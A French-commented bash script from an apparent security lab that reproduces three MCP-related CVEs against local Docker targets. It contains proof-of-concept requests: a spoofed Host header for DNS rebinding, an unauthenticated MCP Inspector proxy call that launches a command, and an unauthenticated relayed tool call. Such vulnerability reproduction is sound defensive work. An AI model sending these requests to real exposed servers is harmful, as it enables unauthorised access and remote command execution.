#!/usr/bin/env bash
# =============================================================================
# MCP-RachiDAR : reproduire les trois CVE du laboratoire, en une commande.
#
# Pourquoi ce script : le README affirme que le labo reproduit trois CVE. Une
# affirmation se vérifie mieux par une commande que par une phrase. Pour chaque
# CVE, on démarre la cible vulnérable (et sa version corrigée quand elle existe),
# on envoie LA MÊME requête aux deux, on compare le code HTTP obtenu à celui
# attendu, puis on arrête tout.
#
# Sécurité : les cibles vulnérables ne démarrent qu'avec le profil « labo »,
# leurs ports sont liés à 127.0.0.1 (docker-compose.yml) et le script les arrête
# à la fin, même en cas d'erreur. Aucune requête ne sort de la machine.
# Mémoire : deux cibles au plus à la fois (machine de 7,2 Go).
#
# Usage : bash scripts/reproduire_cve.sh
# Code de sortie : 0 si les trois CVE se reproduisent, 1 sinon.
# =============================================================================
set -u
cd "$(dirname "$0")/.."

ECHECS=0
EN_COURS=()

# Arrête les cibles démarrées, quoi qu'il arrive (Ctrl-C, erreur).
arreter() {
    if [ "${#EN_COURS[@]}" -gt 0 ]; then
        docker compose --profile labo stop "${EN_COURS[@]}" >/dev/null 2>&1
        EN_COURS=()
    fi
}
trap arreter EXIT

demarrer() {
    EN_COURS=("$@")
    docker compose --profile labo up -d "$@" >/dev/null 2>&1 || {
        echo "Impossible de démarrer : $*" >&2; exit 1; }
}

# Attend qu'un port réponde (n'importe quel code HTTP), 90 s au plus : certaines
# cibles mettent plus de 30 s à démarrer sur une machine lente.
attendre() {
    for _ in $(seq 90); do
        [ "$(curl -s -m 2 -o /dev/null -w '%{http_code}' "http://127.0.0.1:$1/")" != 000 ] && return 0
        sleep 1
    done
    echo "Le port $1 ne répond pas." >&2; return 1
}

# Compare un code obtenu au code attendu et l'affiche.
verifier() {   # libellé attendu obtenu
    if [ "$2" = "$3" ]; then r="OK"; else r="ÉCHEC"; ECHECS=$((ECHECS + 1)); fi
    printf "  %-58s attendu %s, obtenu %s : %s\n" "$1" "$2" "$3" "$r"
}

JSON='Content-Type: application/json'
ACCEPT='Accept: application/json, text/event-stream'
INIT='{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"reproduction","version":"1"}}}'

# --- CVE-2025-66414 : rebinding DNS, SDK MCP TypeScript < 1.24.0 ------------
# Une page piégée fait envoyer par le navigateur une requête dont l'en-tête Host
# est celui de l'attaquant. La version vulnérable l'accepte ; la corrigée refuse.
echo "CVE-2025-66414 (SDK TypeScript 1.23.0 contre 1.24.0, faux en-tête Host)"
demarrer target-dnsrebind-vuln target-dnsrebind-patched
attendre 6300 && attendre 6301
for cas in "6300 200 vulnérable 1.23.0" "6301 403 corrigé 1.24.0"; do
    set -- $cas
    code=$(curl -s -o /dev/null -w '%{http_code}' -m 10 -X POST "http://127.0.0.1:$1/mcp" \
        -H "Host: evil.attacker.example:$1" -H "$JSON" -H "$ACCEPT" -d "$INIT")
    verifier "$3 $4 : initialize avec Host usurpé" "$2" "$code"
done
arreter

# --- CVE-2025-49596 : MCP Inspector < 0.14.1, proxy sans authentification ---
# On demande au proxy, SANS jeton, de lancer la commande inoffensive « true ».
# La version vulnérable s'exécute (200) ; la corrigée exige un jeton (401).
# Note : avec une commande absente ou invalide, la version vulnérable répond 500
# (docs/REFERENCES.md) ; la commande est lancée dans les deux cas.
echo "CVE-2025-49596 (MCP Inspector 0.13.0 contre 0.14.1, aucun jeton)"
demarrer target-inspector-vuln target-inspector-patched
attendre 6277 && attendre 6287
for cas in "6277 200 vulnérable 0.13.0" "6287 401 corrigé 0.14.1"; do
    set -- $cas
    code=$(curl -s -o /dev/null -w '%{http_code}' -m 10 \
        "http://127.0.0.1:$1/sse?transportType=stdio&command=true")
    verifier "$3 $4 : lancer une commande sans jeton" "$2" "$code"
done
arreter

# --- CVE-2026-49257 : mcp-pinot <= 3.0.1, « confused deputy » --------------
# Le serveur MCP accepte un appel d'outil sans authentification et le relaie au
# serveur Pinot avec SES propres droits. Le faux Pinot du labo enregistre ce qu'il
# reçoit : la preuve est la requête relayée dans son journal. Pas de version
# corrigée dans le labo (le correctif 3.1.0 refuse simplement l'exposition).
echo "CVE-2026-49257 (mcp-pinot 3.0.1, appel d'outil sans jeton)"
demarrer fake-pinot target-pinot-vuln
attendre 8080
ENTETES=$(curl -s -D - -o /dev/null -m 10 -X POST http://127.0.0.1:8080/mcp -H "$JSON" -H "$ACCEPT" -d "$INIT")
SESSION=$(printf '%s' "$ENTETES" | awk 'tolower($1)=="mcp-session-id:"{print $2}' | tr -d '\r')
curl -s -o /dev/null -m 10 -X POST http://127.0.0.1:8080/mcp -H "$JSON" -H "$ACCEPT" \
    -H "Mcp-Session-Id: $SESSION" -d '{"jsonrpc":"2.0","method":"notifications/initialized"}'
code=$(curl -s -o /dev/null -w '%{http_code}' -m 20 -X POST http://127.0.0.1:8080/mcp \
    -H "$JSON" -H "$ACCEPT" -H "Mcp-Session-Id: $SESSION" \
    -d '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_tables","arguments":{}}}')
verifier "vulnérable 3.0.1 : appel d'outil list_tables sans jeton" 200 "$code"
if docker logs --since 2m sentinel-fake-pinot 2>&1 | grep -q '"GET /tables'; then relaye=oui; else relaye=non; fi
verifier "requête relayée au serveur Pinot (journal du faux Pinot)" oui "$relaye"
arreter

echo
if [ "$ECHECS" -eq 0 ]; then echo "Les trois CVE se reproduisent."; exit 0; fi
echo "$ECHECS vérification(s) en échec." >&2; exit 1
